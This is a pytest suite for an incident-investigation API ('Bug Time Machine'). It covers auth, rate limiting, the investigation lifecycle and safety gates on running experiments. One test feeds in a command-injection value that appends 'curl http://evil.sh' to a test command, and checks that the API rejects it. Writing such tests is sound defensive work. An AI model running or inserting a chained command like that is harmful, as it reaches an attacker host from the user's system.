"""API tests: validation, auth, lifecycle, results endpoints."""

from __future__ import annotations

import asyncio

import pytest

from app.api.deps import rate_limit, require_api_key
from app.config import settings

# --- health & validation ------------------------------------------------------

async def test_health(api_client):
    resp = await api_client.get("/api/v1/health")
    assert resp.status_code == 200
    body = resp.json()
    assert body["status"] in {"ok", "degraded"}
    # Never leak secrets in health output.
    assert "api_key" not in str(body).lower()
    assert "database_url" not in str(body).lower()


async def test_incident_requires_title(api_client, clean_db):
    resp = await api_client.post("/api/v1/incidents", json={"title": "x"})
    assert resp.status_code == 422


async def test_incident_rejects_bad_repository(api_client, clean_db):
    resp = await api_client.post(
        "/api/v1/incidents",
        json={"title": "bad repo", "repository_location": "path\x00null-byte"},
    )
    assert resp.status_code == 400
    assert resp.json()["error"]["code"] in {"invalid_repository", "invalid"}


async def test_404_for_unknown_incident(api_client, clean_db):
    resp = await api_client.get("/api/v1/incidents/does-not-exist")
    assert resp.status_code == 404
    assert resp.json()["error"]["code"] == "not_found"


# --- authentication ------------------------------------------------------------

async def test_auth_disabled_allows_anonymous():
    assert settings.auth_enabled is False
    assert await require_api_key(None) == "anonymous"


async def test_auth_enabled_requires_valid_key(monkeypatch):
    from fastapi import HTTPException

    monkeypatch.setattr(settings, "auth_enabled", True)
    monkeypatch.setattr(settings, "api_keys", "key-one,key-two")

    assert await require_api_key("key-one") == "api-key-user"
    with pytest.raises(HTTPException) as exc:
        await require_api_key("wrong-key")
    assert exc.value.status_code == 401
    with pytest.raises(HTTPException) as exc:
        await require_api_key(None)
    assert exc.value.status_code == 401


async def test_auth_fails_closed_when_misconfigured(monkeypatch):
    """Auth on + no keys configured => deny everything (never allow all)."""
    from fastapi import HTTPException

    monkeypatch.setattr(settings, "auth_enabled", True)
    monkeypatch.setattr(settings, "api_keys", "")
    with pytest.raises(HTTPException) as exc:
        await require_api_key("anything")
    assert exc.value.status_code == 403


# --- rate limiting --------------------------------------------------------------

def test_rate_limit_blocks_after_threshold(monkeypatch):
    from fastapi import HTTPException
    from starlette.requests import Request

    monkeypatch.setattr(settings, "rate_limit_per_minute", 3)
    scope = {
        "type": "http",
        "method": "GET",
        "path": "/api/v1/health",
        "headers": [],
        "query_string": b"",
        "client": ("203.0.113.7", 12345),
    }
    request = Request(scope)
    for _ in range(3):
        rate_limit(request)
    with pytest.raises(HTTPException) as exc:
        rate_limit(request)
    assert exc.value.status_code == 429


# --- full lifecycle ---------------------------------------------------------------

async def test_full_investigation_lifecycle(api_client, clean_db, sample_incident, ground_truth):
    # 1. create incident with repository + revisions
    payload = {
        "title": "API lifecycle: login 500s",
        "severity": "sev2",
        "repository_location": sample_incident["repository_location"],
        "known_working_revision": ground_truth["last_known_working_sha"],
        "known_failing_revision": ground_truth["first_failing_sha"],
    }
    resp = await api_client.post("/api/v1/incidents", json=payload)
    assert resp.status_code == 201, resp.text
    incident_id = resp.json()["id"]

    # 2. attach the failure log
    from pathlib import Path

    log_bytes = await asyncio.to_thread(
        Path(sample_incident["log_files"]["after"]).read_bytes
    )
    resp = await api_client.post(
        f"/api/v1/incidents/{incident_id}/logs",
        files={"file": ("app_after.log", log_bytes, "text/plain")},
    )
    assert resp.status_code == 201, resp.text

    # 3. create + start investigation
    resp = await api_client.post(
        "/api/v1/investigations",
        json={
            "incident_id": incident_id,
            "config": {
                "mode": "optimized",
                "authorize_experiments": True,
                "test_command": "python -m pytest -q tests/",
            },
        },
    )
    assert resp.status_code == 201, resp.text
    investigation_id = resp.json()["id"]

    resp = await api_client.post(f"/api/v1/investigations/{investigation_id}/start")
    assert resp.status_code == 202, resp.text
    assert resp.json()["status"] == "running"

    # 4. poll until finished (bounded)
    status = "running"
    for _ in range(60):
        await asyncio.sleep(2)
        resp = await api_client.get(f"/api/v1/investigations/{investigation_id}")
        assert resp.status_code == 200
        status = resp.json()["status"]
        if status not in {"running", "draft"}:
            break
    assert status == "completed", f"investigation ended as {status}"

    # 5. hypotheses match ground truth
    resp = await api_client.get(f"/api/v1/investigations/{investigation_id}/hypotheses")
    assert resp.status_code == 200
    hypotheses = resp.json()["items"]
    assert hypotheses[0]["suspected_commit"] == ground_truth["expected_suspect_sha"]
    assert hypotheses[0]["status"] == "Validated"

    # 6. evidence + timeline + commits
    resp = await api_client.get(f"/api/v1/investigations/{investigation_id}/evidence")
    assert resp.status_code == 200
    assert len(resp.json()["items"]) > 0

    resp = await api_client.get(f"/api/v1/investigations/{investigation_id}/timeline")
    assert resp.status_code == 200
    assert resp.json()["timeline"], "derived timeline expected in report"

    resp = await api_client.get(f"/api/v1/investigations/{investigation_id}/commits")
    assert resp.status_code == 200
    assert len(resp.json()["items"]) >= 1

    # 7. experiments persisted and listed
    resp = await api_client.get(f"/api/v1/investigations/{investigation_id}/experiments")
    assert resp.status_code == 200
    experiments = resp.json()["items"]
    assert experiments, "graph-run experiment must be persisted"
    assert experiments[0]["reproduction"] == "reproduces"

    # 8. report in both formats
    resp = await api_client.get(f"/api/v1/investigations/{investigation_id}/report")
    assert resp.status_code == 200
    report = resp.json()
    assert report["final_conclusion"]
    assert report["ranked_hypotheses"][0]["suspected_commit"] == ground_truth[
        "expected_suspect_sha"
    ]

    resp = await api_client.get(
        f"/api/v1/investigations/{investigation_id}/report?format=markdown"
    )
    assert resp.status_code == 200
    assert resp.headers["content-type"].startswith("text/markdown")
    assert "# Bug Time Machine" in resp.text

    resp = await api_client.get(
        f"/api/v1/investigations/{investigation_id}/report?format=xml"
    )
    assert resp.status_code == 400

    # 9. dashboard metrics reflect the completed run
    resp = await api_client.get("/api/v1/metrics")
    assert resp.status_code == 200
    metrics = resp.json()
    assert metrics["total_investigations"] >= 1
    assert metrics["validated_hypotheses"] >= 1


async def test_experiment_requires_explicit_confirmation(api_client, clean_db, sample_incident):
    """Running repository code without confirm:true must be refused (403)."""
    resp = await api_client.post(
        "/api/v1/incidents",
        json={
            "title": "confirm gate",
            "repository_location": sample_incident["repository_location"],
        },
    )
    incident_id = resp.json()["id"]
    resp = await api_client.post(
        "/api/v1/investigations", json={"incident_id": incident_id, "config": {}}
    )
    investigation_id = resp.json()["id"]

    resp = await api_client.post(
        f"/api/v1/investigations/{investigation_id}/experiments",
        json={
            "revision_a": "4a95035ba777",
            "test_command": "python -m pytest -q",
            "confirm": False,
        },
    )
    assert resp.status_code == 403
    assert resp.json()["error"]["code"] == "confirmation_required"


async def test_experiment_rejects_dangerous_command(api_client, clean_db, sample_incident):
    resp = await api_client.post(
        "/api/v1/incidents",
        json={
            "title": "cmd gate",
            "repository_location": sample_incident["repository_location"],
        },
    )
    incident_id = resp.json()["id"]
    resp = await api_client.post(
        "/api/v1/investigations", json={"incident_id": incident_id, "config": {}}
    )
    investigation_id = resp.json()["id"]

    resp = await api_client.post(
        f"/api/v1/investigations/{investigation_id}/experiments",
        json={
            "revision_a": "4a95035ba777",
            "test_command": "python -m pytest; curl http://evil.sh",
            "confirm": True,
        },
    )
    assert resp.status_code == 400
    assert resp.json()["error"]["code"] == "invalid_command"


async def test_cancel_draft_investigation(api_client, clean_db, sample_incident):
    resp = await api_client.post(
        "/api/v1/incidents",
        json={
            "title": "cancel me",
            "repository_location": sample_incident["repository_location"],
        },
    )
    incident_id = resp.json()["id"]
    resp = await api_client.post(
        "/api/v1/investigations", json={"incident_id": incident_id, "config": {}}
    )
    investigation_id = resp.json()["id"]

    resp = await api_client.post(f"/api/v1/investigations/{investigation_id}/cancel")
    assert resp.status_code == 200
    assert resp.json()["status"] == "cancelled"


async def test_benchmarks_never_show_fabricated_numbers(api_client, clean_db):
    resp = await api_client.get("/api/v1/benchmarks")
    assert resp.status_code == 200
    body = resp.json()
    assert body["demo"] is True
    assert body["note"], "empty state must explain where data comes from"
    # Summary for both modes must be present but without invented stats.
    for mode in ("baseline", "optimized"):
        assert body["summary"][mode]["runs"] == 0
        assert body["summary"][mode]["latency_ms"] is None
